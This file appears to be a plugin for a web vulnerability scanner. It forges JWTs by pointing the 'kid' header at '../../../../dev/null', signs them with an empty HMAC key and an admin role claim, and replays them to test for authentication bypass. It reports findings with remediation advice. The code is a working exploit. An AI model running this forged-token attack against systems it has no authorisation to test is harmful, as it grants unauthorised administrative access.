'use strict';

const util = require('../util');

/**
 * JWT `kid` header injection (path traversal to a chosen key).
 *
 * The server takes `kid` from the token header and joins it to a key directory.
 * `../../../../dev/null` resolves to an empty file, and HMAC accepts an empty
 * key, so the attacker signs the token themselves. This is a full auth bypass,
 * not a parsing curiosity.
 */
module.exports = {
  id: 'jwt-kid',
  name: 'JWT kid path traversal',
  category: 'API',
  severity: 'Critical',
  description: 'Fetches a legitimate token, replaces the kid header with a traversal to an empty file, signs the result with an empty HMAC key, and replays it at the protected endpoint. Acceptance means the signature is being verified with a key the attacker selected.',
  tags: ['jwt', 'auth-bypass', 'api', 'path-traversal'],
  params: [
    { name: 'tokenPath', label: 'Token endpoint', default: '/jwt/token-kid', placeholder: '/api/token' },
    { name: 'adminPath', label: 'Protected endpoint', default: '/jwt/admin-kid', placeholder: '/api/admin' },
    { name: 'kidPayload', label: 'kid payload', default: '../../../../dev/null', help: 'A traversal that resolves to an empty or known file' },
    { name: 'roleField', label: 'Role claim', default: 'role' },
    { name: 'adminValue', label: 'Admin value', default: 'admin' },
  ],
  async run(ctx) {
    const tokenPath = String(ctx.params.tokenPath || '/jwt/token-kid');
    const adminPath = String(ctx.params.adminPath || '/jwt/admin-kid');
    const kidPayload = String(ctx.params.kidPayload || '../../../../dev/null');
    const roleField = String(ctx.params.roleField || 'role');
    const adminValue = String(ctx.params.adminValue || 'admin');

    const tokenRes = await ctx.http(tokenPath);
    if (!tokenRes.ok) { ctx.log(`token request failed: ${tokenRes.error}`); return; }
    const match = /eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*/.exec(String(tokenRes.body || ''));
    if (!match) { ctx.log('no JWT in the token response'); return; }
    const decoded = util.decodeJwt(match[0]);
    if (!decoded) { ctx.log('token did not decode'); return; }
    ctx.log(`legit token alg=${decoded.header.alg} kid=${decoded.header.kid || '-'}`);

    /* The forged signature is HMAC over the new header and payload with an
       empty key. A server that opens the file named by kid accepts it. */
    const forged = util.signHs256(
      { ...decoded.payload, [roleField]: adminValue },
      '',
      { alg: 'HS256', typ: 'JWT', kid: kidPayload },
    );

    const res = await ctx.http(adminPath, { headers: { Authorization: `Bearer ${forged}` } });
    if (!res.ok) { ctx.log(`admin request failed: ${res.error}`); return; }
    const body = String(res.body || '');
    const rejected = res.status === 401 || res.status === 403 || /invalid|unauthorized|forbidden|bad signature/i.test(body);
    ctx.log(`kid traversal → ${res.status} accepted=${!rejected}`);
    if (rejected) return;

    ctx.finding({
      severity: 'Critical',
      title: `JWT kid traversal accepted: ${adminValue} token signed with an empty key`,
      endpoint: res.url,
      param: 'kid',
      payload: kidPayload,
      confidence: 'confirmed',
      evidence: {
        status: res.status,
        originalKid: decoded.header.kid || null,
        kidPayload,
        role: adminValue,
        sample: body.slice(0, 400),
      },
      remediation: 'Never build a key path from a token header. Map kid to a fixed key set, reject path separators and traversal, and fail closed when the file is missing or empty.',
    });
  },
};